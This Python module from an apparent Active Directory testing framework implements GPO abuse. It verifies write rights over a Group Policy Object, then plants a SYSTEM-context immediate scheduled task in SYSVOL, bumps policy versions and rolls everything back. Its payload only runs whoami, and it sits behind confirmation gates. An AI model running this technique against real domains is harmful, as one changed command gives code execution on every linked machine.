"""GPO-ABUSE proof recipe with guarded Group Policy writes.

The executor confirms the operator's GPO ACE, requires a readable and matching
LDAP/SYSVOL version baseline, and currently requires an existing
ScheduledTasks.xml so byte-identical task restoration is possible. It writes a
uniquely marked harmless ImmediateTaskV2, reads back its exact bytes, registers
the documented Scheduled Tasks client-side extension, and advances the computer
version in both gpt.ini and LDAP. It reads each value back before accepting a
linked-client marker. Rollback restores the task and original extension list,
advances both computer versions again, and verifies all four artifacts.

The recipe remains unverified: the owned lab has no existing ScheduledTasks.xml,
so a deletion-capable rollback path and linked-client live proof are still
required. The task is removed during rollback; no reusable capability is
produced. A destructive confirmation gate runs before every SYSVOL write.
"""
from __future__ import annotations
from .. import netresolve

import re
import secrets
import time
import uuid
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Optional

from ..recommend import ParamSpec, ParamValue, values
from ..predicates import file_present_nonempty
from .. import proof
from .. import states
from .base import (ValidationExecutor, ExecutorContext, StepRecord, RunResult,
                   redact_argv)
from .acl_common import dacledit_read_argv, confirm_ace, _RE_ACE_GENERIC_ALL, _RE_ACE_GENERIC_WRITE
from .gpo_protocol import (GpoProtocolError, add_task_extension, next_machine_version,
                           parse_gpt_version, rewrite_gpt_version)


# Numeric extraction only; readback, rather than a write message, proves a
# version change.
_RE_GPO_VERSION_VALUE = re.compile(r"versionNumber\s*[:=]\s*(-?\d+)", re.I)
_RE_GPO_EXT_VALUE = re.compile(r"(?im)^gPCMachineExtensionNames:\s*(.*)$")
_GUID = re.compile(
    r"(?:\{[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
    r"[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\}|"
    r"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
    r"[0-9a-fA-F]{4}-[0-9a-fA-F]{12})\Z"
)


def _validate_gpo_guid(value: Any) -> Optional[str]:
    return None if isinstance(value, str) and _GUID.fullmatch(value) else "must be a GPO GUID"

def _tool_errored(res: RunResult) -> bool:
    return bool(res.error) or res.timed_out or res.returncode is None


def _domain_dn(domain: str) -> str:
    """``lab.example`` -> ``DC=lab,DC=example``."""
    return ",".join(f"DC={label}" for label in (domain or "").split(".") if label)


def _gpo_dn(gpo_guid: str, domain: str) -> str:
    return f"CN={{{(gpo_guid or '').strip('{}')}}},CN=Policies,CN=System,{_domain_dn(domain)}"


def _sysvol_tasks_unc(domain: str, gpo_guid: str) -> str:
    guid = (gpo_guid or "").strip("{}")
    return (f"SYSVOL\\{domain}\\Policies\\{{{guid}}}\\Machine\\Preferences\\"
            "ScheduledTasks\\ScheduledTasks.xml")


def _sysvol_gpt_unc(domain: str, gpo_guid: str) -> str:
    guid = (gpo_guid or "").strip("{}")
    return f"SYSVOL\\{domain}\\Policies\\{{{guid}}}\\gpt.ini"


def _nxc_auth_flags(cfg) -> list[str]:
    return netresolve.nxc_auth_flags(cfg)


def _bloodyad_auth_argv(cfg, dc: str) -> list[str]:
    argv = ["bloodyAD", "-d", cfg.domain, "-u", cfg.username or ""]
    if cfg.nt_hash:
        argv += ["-H", cfg.nt_hash]
    elif cfg.password is not None:
        argv += ["-p", cfg.password]
    argv += ["--host", dc]
    return argv


def _task_xml(marker: str) -> bytes:
    """A harmless, uniquely-marked proof task -- never a real payload."""
    name = f"t3_gpo_abuse_{marker}"
    uid = "{" + str(uuid.uuid5(uuid.NAMESPACE_OID, name)).upper() + "}"
    changed = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
    return (
        '<?xml version="1.0" encoding="utf-8"?>'
        '<ScheduledTasks clsid="{CC63F200-7309-4ba0-B154-A71CD118DBCC}">'
        '<ImmediateTaskV2 clsid="{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}" '
        f'name="{name}" image="2" changed="{changed}" uid="{uid}">'
        f'<Properties action="C" name="{name}" runAs="NT AUTHORITY\\SYSTEM" '
        'logonType="ServiceAccount">'
        '<Task version="1.2"><Principals><Principal id="Author">'
        '<UserId>S-1-5-18</UserId><LogonType>ServiceAccount</LogonType>'
        '<RunLevel>HighestAvailable</RunLevel></Principal></Principals>'
        '<Settings><Enabled>true</Enabled></Settings>'
        '<Actions Context="Author"><Exec>'
        '<Command>cmd.exe</Command>'
        f'<Arguments>/c whoami &gt; C:\\Windows\\Temp\\t3_gpo_abuse_{marker}.txt'
        '</Arguments></Exec></Actions></Task></Properties></ImmediateTaskV2>'
        '</ScheduledTasks>'
    ).encode("utf-8")


class GpoAbuseExecutor(ValidationExecutor):
    technique = "GPO-ABUSE"
    technique_class = "acl"
    terminal_kind = "file_write_readback"
    mutating = True
    destructive = True
    verified_recipe = False
    # The harmless marker proves client execution, but rollback removes the
    # task and yields no reusable credential or access capability.
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset()
    recipe_ref = ("T3 GPO-ABUSE = dacledit read (confirm precondition GenericAll/"
                  "GenericWrite over the GPO AD object) ; DESTRUCTIVE-CONFIRM gate "
                  "; require matching LDAP/GPT versions and existing task file ; "
                  "write/readback harmless ImmediateTaskV2, Scheduled Tasks CSE, "
                  "and both computer versions ; verify linked-client marker ; "
                  "ROLLBACK task/CSE restore and dual-version forward bump with "
                  "readback (recipe-known, NOT lab-proven)")

    # ---------------------------------------------------------------- params
    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        entity = finding.entity or {}
        return [
            ParamSpec(
                name="gpo_guid", kind="free",
                description="The GPO's GUID (with or without braces). Requires an "
                            "already-held GenericAll/GenericWrite ACE over its AD "
                            "object. DESTRUCTIVE -- deploys a SYSTEM-context "
                            "scheduled task to every computer the GPO links to.",
                recommended=entity.get("gpo_guid") or "",
                rationale="The GPO identifier of the aranum ACL finding.",
                required=True,
                validator=_validate_gpo_guid,
            ),
            ParamSpec(
                name="dc_host", kind="target_host",
                description="The domain controller SYSVOL is read/written through.",
                recommended=ctx.config.dc_ip,
                rationale="The configured DC -- already the SYSVOL owner for every "
                          "other T3/FULL recipe's own DC-IP default.",
                required=True,
            ),
            ParamSpec(
                name="linked_host", kind="target_host",
                description="One machine linked to the GPO, used to verify the "
                            "task actually ran there. Without it, the task write "
                            "can be checked but execution remains unproved.",
                recommended=entity.get("linked_host") or "",
                rationale="Optional -- the aranum finding's own linked-computer "
                          "fact, if any.",
                required=False,
            ),
        ]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict[str, Any]:
        gpo_guid = params["gpo_guid"].value or ""
        return {"domain": ctx.config.domain, "gpo_guid": gpo_guid}

    def steps_preview(self, ctx, finding, params) -> list[str]:
        v = values(params)
        dc = v["dc_host"] or ctx.config.dc_ip
        gpo_dn = _gpo_dn(v["gpo_guid"], ctx.config.domain)
        unc = _sysvol_tasks_unc(ctx.config.domain, v["gpo_guid"])
        lines = [
            f"impacket-dacledit -action read -target '{gpo_dn}' -dc-ip {dc} <auth>  "
            "(confirm precondition GenericAll/GenericWrite over the GPO object)",
            "*** DESTRUCTIVE: warn-press-yes confirmation required (code-exec "
            "side effect) ***",
            f"nxc smb {dc} <auth> --get-file '{unc}' <out_dir>/baseline_tasks.xml  "
            "(BASELINE snapshot -- absent stops before any write)",
            f"nxc smb {dc} <auth> --put-file <out_dir>/malicious_tasks.xml '{unc}'  "
            "(immediate SYSTEM task, harmless uniquely-marked proof command)",
            f"nxc smb {dc} <auth> --get-file '{unc}' <readback>  (byte-compare = "
            "task write confirmed)",
            f"bloodyAD ... --host {dc} set object '{gpo_dn}' "
            "gPCMachineExtensionNames <scheduled-task CSE>; write/readback "
            "gpt.ini and LDAP computer version (same value)",
        ]
        if v["linked_host"]:
            lines.append(f"bounded poll: nxc smb {v['linked_host']} <auth> "
                         "--get-file the marker file  (best-effort execution "
                         "confirmation)")
        else:
            lines.append("no linked_host -> execution NOT independently "
                         "confirmed (advisory attached)")
        lines.append("ROLLBACK: byte-identical task and CSE restore; advance "
                     "both computer versions again and verify readback")
        return lines

    # ---------------------------------------------------------------- execute
    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        cfg = ctx.config
        v = values(params)
        gpo_guid = v["gpo_guid"]
        dc = v["dc_host"] or cfg.dc_ip
        linked_host = v["linked_host"] or ""
        gpo_dn = _gpo_dn(gpo_guid, cfg.domain)
        unc = _sysvol_tasks_unc(cfg.domain, gpo_guid)
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode, note=note))

        # 1) confirm the PRECONDITION ACE over the GPO's AD object -----------
        read_argv = dacledit_read_argv(cfg, gpo_dn, dc)
        res = ctx.runner.run(read_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        read_text = (res.stdout or "") + (res.stderr or "")
        confirmed = confirm_ace(res, read_text, trustee=cfg.username or "",
                               right_res=(_RE_ACE_GENERIC_ALL, _RE_ACE_GENERIC_WRITE))
        record("confirm_precondition", read_argv, res, confirmed is not False,
              note="precondition confirmed" if confirmed else
                   ("precondition insufficient" if confirmed is False else "unconfirmed"))
        if confirmed is False:
            errors.append("gpo_abuse_not_confirmed")
            return self._artifact(steps, gate, mutation, None, False, errors)
        if confirmed is None:
            errors.append("advisory:gpo_abuse_unconfirmed_attempting_anyway")

        # 2) DESTRUCTIVE-CONFIRM gate -- BEFORE any SYSVOL write ---------------
        detail = {"gpo": gpo_guid, "linked_host": linked_host}
        approved = ctx.destructive_confirmer.confirm("gpo_abuse_immediate_task", detail)
        if not approved:
            gate["classifier"] = "denied"
            gate["op"] = "gpo_abuse_immediate_task"
            errors.append("gate_denied:gpo_abuse_immediate_task")
            return self._artifact(steps, gate, mutation, None, False, errors)
        gate["classifier"] = "approved"
        gate["op"] = "gpo_abuse_immediate_task"

        # LDAP and SYSVOL must describe the same policy version before any
        # task or policy write. An unreadable or inconsistent baseline cannot
        # be safely advanced and later verified.
        version_argv = _bloodyad_auth_argv(cfg, dc) + [
            "get", "object", gpo_dn, "--attr", "versionNumber"]
        res = ctx.runner.run(version_argv, timeout=cfg.tool_timeout_s)
        match = (_RE_GPO_VERSION_VALUE.search((res.stdout or "") + (res.stderr or ""))
                 if res.returncode == 0 and not _tool_errored(res) else None)
        ldap_version = int(match.group(1)) if match else None
        record("baseline_ldap_version", version_argv, res, ldap_version is not None)
        gpt_path = out_dir / "baseline_gpt.ini"
        gpt_path.unlink(missing_ok=True)
        gpt_argv = ["nxc", "smb", dc, *_nxc_auth_flags(cfg), "--get-file",
                    _sysvol_gpt_unc(cfg.domain, gpo_guid), str(gpt_path)]
        res = ctx.runner.run(gpt_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        try:
            gpt_version = (parse_gpt_version(gpt_path.read_bytes())
                           if res.returncode == 0 and not _tool_errored(res) else None)
        except (OSError, GpoProtocolError):
            gpt_version = None
        record("baseline_gpt_version", gpt_argv, res, gpt_version is not None)
        if (ldap_version is None or not 0 <= ldap_version <= 0xFFFFFFFF
                or gpt_version is None or ldap_version != gpt_version):
            errors.append("gpo_version_baseline_invalid")
            return self._artifact(steps, gate, mutation, None, False, errors)
        ext_argv = _bloodyad_auth_argv(cfg, dc) + [
            "get", "object", gpo_dn, "--attr", "gPCMachineExtensionNames"]
        res = ctx.runner.run(ext_argv, timeout=cfg.tool_timeout_s)
        ext_match = (_RE_GPO_EXT_VALUE.search((res.stdout or "") + (res.stderr or ""))
                     if res.returncode == 0 and not _tool_errored(res) else None)
        baseline_extension = ext_match.group(1).strip() if ext_match else None
        try:
            staged_extension = add_task_extension(baseline_extension)
            ext_valid = baseline_extension is not None
        except GpoProtocolError:
            staged_extension, ext_valid = "", False
        record("baseline_machine_extensions", ext_argv, res, ext_valid)
        if not ext_valid:
            errors.append("gpo_extension_baseline_invalid")
            return self._artifact(steps, gate, mutation, None, False, errors)
        gpt_unc = _sysvol_gpt_unc(cfg.domain, gpo_guid)
        gpt_bytes = gpt_path.read_bytes()
        new_version = next_machine_version(ldap_version)
        staged_gpt = rewrite_gpt_version(gpt_bytes, ldap_version, new_version)
        rollback_version = next_machine_version(new_version)
        rollback_gpt = rewrite_gpt_version(staged_gpt, new_version, rollback_version)

        # 3) BASELINE snapshot -- read BEFORE any mutation; absent stops until
        #    a deletion-capable rollback adapter is available. --------------
        baseline_path = out_dir / "baseline_tasks.xml"
        baseline_path.unlink(missing_ok=True)
        base_get_argv = ["nxc", "smb", dc, *_nxc_auth_flags(cfg),
                        "--get-file", unc, str(baseline_path)]
        res = ctx.runner.run(base_get_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        baseline_existed = bool(res.returncode == 0 and not _tool_errored(res)
                                and file_present_nonempty(str(baseline_path)))
        baseline_bytes = baseline_path.read_bytes() if baseline_existed else None
        record("baseline_snapshot", base_get_argv, res, not _tool_errored(res),
              note=(f"baseline present ({len(baseline_bytes)} bytes)" if baseline_existed
                    else "baseline absent (no existing ScheduledTasks.xml)"))
        if not baseline_existed:
            # The current NXC transfer adapter cannot delete a newly created
            # file. Restoring an empty skeleton would leave an artifact and
            # must never be reported as verified cleanup.
            errors.append("gpo_task_baseline_absent")
            return self._artifact(steps, gate, mutation, None, False, errors)

        # 4) write the malicious ScheduledTasks.xml (an immediate SYSTEM task
        #    running a harmless, uniquely-marked proof command) + immediate
        #    readback-and-byte-compare = "task write confirmed" (never the
        #    put call's own exit code / UNVERIFIED stdout wording) ----------
        marker = secrets.token_hex(8)
        malicious_bytes = _task_xml(marker)
        malicious_path = out_dir / "malicious_tasks.xml"
        malicious_path.write_bytes(malicious_bytes)
        put_argv = ["nxc", "smb", dc, *_nxc_auth_flags(cfg),
                   "--put-file", str(malicious_path), unc]
        ctx._pending_teardown = {"args": (
            dc, gpo_dn, unc, marker, baseline_existed, baseline_bytes,
            baseline_extension, gpt_unc, rollback_gpt, rollback_version)}
        res = ctx.runner.run(put_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        put_ran = res.returncode == 0 and not _tool_errored(res)
        record("write_malicious_task", put_argv, res, put_ran,
              note="put issued" if put_ran else "put call errored")

        write_readback_path = out_dir / "write_readback_tasks.xml"
        write_readback_path.unlink(missing_ok=True)
        get_argv = ["nxc", "smb", dc, *_nxc_auth_flags(cfg),
                   "--get-file", unc, str(write_readback_path)]
        res = ctx.runner.run(get_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        task_write_confirmed = (res.returncode == 0 and not _tool_errored(res)
                                and file_present_nonempty(str(write_readback_path))
                                and write_readback_path.read_bytes() == malicious_bytes)
        record("confirm_task_write", get_argv, res, task_write_confirmed,
              note="task write confirmed (byte-identical readback)"
                   if task_write_confirmed else "task write NOT confirmed")
        if not task_write_confirmed:
            errors.append("gpo_abuse_task_write_not_confirmed")
            return self._artifact(steps, gate, mutation, None, False, errors)
        mutation["applied"] = True

        # 5) register the Scheduled Tasks CSE and advance both computer-version
        #    halves. Every write is followed by an independent readback.
        extension_ok = self._set_extension(
            ctx, cfg, dc, gpo_dn, staged_extension, record, "apply")
        versions_ok = self._write_version_pair(
            ctx, cfg, dc, gpo_dn, gpt_unc, staged_gpt, new_version, record, "apply")
        if not extension_ok or not versions_ok:
            errors.append("gpo_policy_write_unverified")
            self._rollback(ctx, cfg, *ctx._pending_teardown["args"],
                           mutation, steps, errors, record)
            return self._artifact(steps, gate, mutation, None, False, errors)

        # 6) best-effort exercise, never over-claimed --------------------------
        exercise_ok = False
        if linked_host:
            exercise_ok = self._poll_exercise(ctx, cfg, linked_host, marker,
                                              out_dir, record)
        else:
            errors.append("advisory:no_linked_host_exercise_not_confirmed")

        ok = exercise_ok
        predicate = (f"deployed an immediate SYSTEM-context scheduled task via a "
                    f"writable GPO ({gpo_guid})" +
                    (f" linked to {linked_host}, execution confirmed" if exercise_ok
                     else " -- execution not independently confirmed"))
        terminal_fact = proof.build_terminal_fact(
            self.terminal_kind, ok=ok, predicate=predicate,
            proof_token=proof.proof_token(
                "GPO-ABUSE", cfg.domain, gpo_guid, linked_host or "",
                "task_confirmed" if exercise_ok else "task_deployed_unconfirmed"),
            extra={"gpo_guid": gpo_guid, "linked_host": linked_host or None},
        )

        # 7) rollback: byte-identical restore + versionNumber bumped forward
        #    again (monotonic, never decremented) -----------------------------
        self._rollback(ctx, cfg, *ctx._pending_teardown["args"],
                       mutation, steps, errors, record)

        complete = bool(ok and mutation["rollback"]["verified"])
        return self._artifact(steps, gate, mutation, terminal_fact, complete, errors)

    # ---------------------------------------------------------------- helpers
    def _set_extension(self, ctx, cfg, dc, gpo_dn, value, record, prefix) -> bool:
        set_argv = _bloodyad_auth_argv(cfg, dc) + [
            "set", "object", gpo_dn, "gPCMachineExtensionNames", "-v", value]
        res = ctx.runner.run(set_argv, timeout=cfg.tool_timeout_s)
        record(prefix + "_extension_write", set_argv, res,
               res.returncode == 0 and not _tool_errored(res))
        get_argv = _bloodyad_auth_argv(cfg, dc) + [
            "get", "object", gpo_dn, "--attr", "gPCMachineExtensionNames"]
        res = ctx.runner.run(get_argv, timeout=cfg.tool_timeout_s)
        match = (_RE_GPO_EXT_VALUE.search((res.stdout or "") + (res.stderr or ""))
                 if res.returncode == 0 and not _tool_errored(res) else None)
        verified = bool(match and match.group(1).strip() == value)
        record(prefix + "_extension_readback", get_argv, res, verified)
        return verified

    def _write_version_pair(self, ctx, cfg, dc, gpo_dn, gpt_unc, gpt_data,
                            version, record, prefix) -> bool:
        """Write/read back SYSVOL and LDAP computer versions, in that order."""
        out_dir = Path(ctx.output_dir)
        source = out_dir / (prefix + "_gpt.ini")
        source.write_bytes(gpt_data)
        put_argv = ["nxc", "smb", dc, *_nxc_auth_flags(cfg),
                    "--put-file", str(source), gpt_unc]
        res = ctx.runner.run(put_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        record(prefix + "_gpt_write", put_argv, res,
               res.returncode == 0 and not _tool_errored(res))
        readback = out_dir / (prefix + "_gpt_readback.ini")
        readback.unlink(missing_ok=True)
        get_argv = ["nxc", "smb", dc, *_nxc_auth_flags(cfg),
                    "--get-file", gpt_unc, str(readback)]
        res = ctx.runner.run(get_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        gpt_ok = bool(res.returncode == 0 and not _tool_errored(res)
                      and readback.is_file() and readback.read_bytes() == gpt_data)
        record(prefix + "_gpt_readback", get_argv, res, gpt_ok)
        set_argv = _bloodyad_auth_argv(cfg, dc) + [
            "set", "object", gpo_dn, "versionNumber", "-v", str(version)]
        res = ctx.runner.run(set_argv, timeout=cfg.tool_timeout_s)
        record(prefix + "_ldap_version_write", set_argv, res,
               res.returncode == 0 and not _tool_errored(res))
        get_argv = _bloodyad_auth_argv(cfg, dc) + [
            "get", "object", gpo_dn, "--attr", "versionNumber"]
        res = ctx.runner.run(get_argv, timeout=cfg.tool_timeout_s)
        match = (_RE_GPO_VERSION_VALUE.search((res.stdout or "") + (res.stderr or ""))
                 if res.returncode == 0 and not _tool_errored(res) else None)
        ldap_ok = bool(match and int(match.group(1)) == version)
        record(prefix + "_ldap_version_readback", get_argv, res, ldap_ok)
        return gpt_ok and ldap_ok

    def _poll_exercise(self, ctx, cfg, linked_host, marker, out_dir, record) -> bool:
        """Best-effort, bounded poll for the marker file the deployed task
        drops. NEVER over-claimed: a timeout is an honest "not confirmed",
        never a failure of the technique itself (see module docstring).
        Bounded exactly like ``process_manager.py``'s own ``poll_for_capture``
        loop, just without the ``ProcessManager`` chassis -- this is a short,
        fire-each-iteration SMB check, not a long-running listener (plan §2.7).
        """
        marker_path = out_dir / f"exercise_marker_{marker}.txt"
        marker_path.unlink(missing_ok=True)
        get_argv = ["nxc", "smb", linked_host, *_nxc_auth_flags(cfg), "--get-file",
                   f"C:\\Windows\\Temp\\t3_gpo_abuse_{marker}.txt", str(marker_path)]
        start = time.monotonic()
        while True:
            res = ctx.runner.run(get_argv, timeout=cfg.tool_timeout_s)
            if (res.returncode == 0 and not _tool_errored(res)
                    and file_present_nonempty(str(marker_path))):
                record("exercise_poll", get_argv, res, True,
                      note=f"marker confirmed on {linked_host}")
                return True
            if time.monotonic() - start >= cfg.tool_timeout_s:
                record("exercise_poll", get_argv, res, False,
                      note=f"marker not observed on {linked_host} within "
                           f"{cfg.tool_timeout_s}s (bounded, honest no-capture)")
                return False
            time.sleep(cfg.poll_interval_s)

    def teardown(self, ctx, obligation) -> dict:
        mutation = {"applied": True,
                    "rollback": {"performed": False, "method": None, "verified": False}}
        self._rollback(ctx, ctx.config, *obligation["args"], mutation, [], [],
                       lambda *args, **kwargs: None)
        return mutation["rollback"]

    # ---------------------------------------------------------------- rollback
    def _rollback(self, ctx, cfg, dc, gpo_dn, unc, marker, baseline_existed,
                  baseline_bytes, baseline_extension, gpt_unc, rollback_gpt,
                  rollback_version, mutation, steps, errors, record) -> None:
        if not mutation["applied"]:
            return
        out_dir = Path(ctx.output_dir)
        if ctx.authorizer.authorize("rollback", {"gpo_dn": gpo_dn}) == "denied":
            errors.append("gate_denied:rollback")
            return
        mutation["rollback"]["performed"] = True
        mutation["rollback"]["method"] = (
            "SYSVOL task restore + CSE restore + matched GPT/LDAP version forward bump")

        if not baseline_existed or baseline_bytes is None:
            errors.append("rollback_unverified")
            return
        restore_bytes = baseline_bytes
        restore_source = out_dir / "restore_source_tasks.xml"
        restore_source.write_bytes(restore_bytes)
        put_argv = ["nxc", "smb", dc, *_nxc_auth_flags(cfg),
                   "--put-file", str(restore_source), unc]
        res = ctx.runner.run(put_argv, timeout=cfg.tool_timeout_s)
        put_ran = res.returncode == 0 and not _tool_errored(res)
        record("rollback_restore_put", put_argv, res, put_ran,
              note="baseline restored")

        restore_readback = out_dir / "restore_readback_tasks.xml"
        restore_readback.unlink(missing_ok=True)
        get_argv = ["nxc", "smb", dc, *_nxc_auth_flags(cfg),
                   "--get-file", unc, str(restore_readback)]
        res = ctx.runner.run(get_argv, timeout=cfg.tool_timeout_s)
        restored_bytes = (restore_readback.read_bytes()
                          if file_present_nonempty(str(restore_readback)) else None)
        bind_ok = res.returncode == 0 and not _tool_errored(res) and restored_bytes is not None
        verified = bool(bind_ok and restored_bytes == baseline_bytes)
        record("rollback_verify_readback", get_argv, res, verified,
              note="byte-identical restore confirmed" if verified
                   else "restore not confirmed (unverified)")

        extension_ok = self._set_extension(
            ctx, cfg, dc, gpo_dn, baseline_extension, record, "rollback")
        versions_ok = self._write_version_pair(
            ctx, cfg, dc, gpo_dn, gpt_unc, rollback_gpt,
            rollback_version, record, "rollback")
        errors.append("advisory:gpo_version_number_not_reverted_monotonic_versioning")

        mutation["rollback"]["verified"] = verified and extension_ok and versions_ok
        if not mutation["rollback"]["verified"]:
            errors.append("rollback_unverified")

    @staticmethod
    def _artifact(steps, gate, mutation, terminal_fact, complete, errors) -> dict:
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": mutation, "terminal_fact": terminal_fact,
                "complete": complete, "errors": errors}
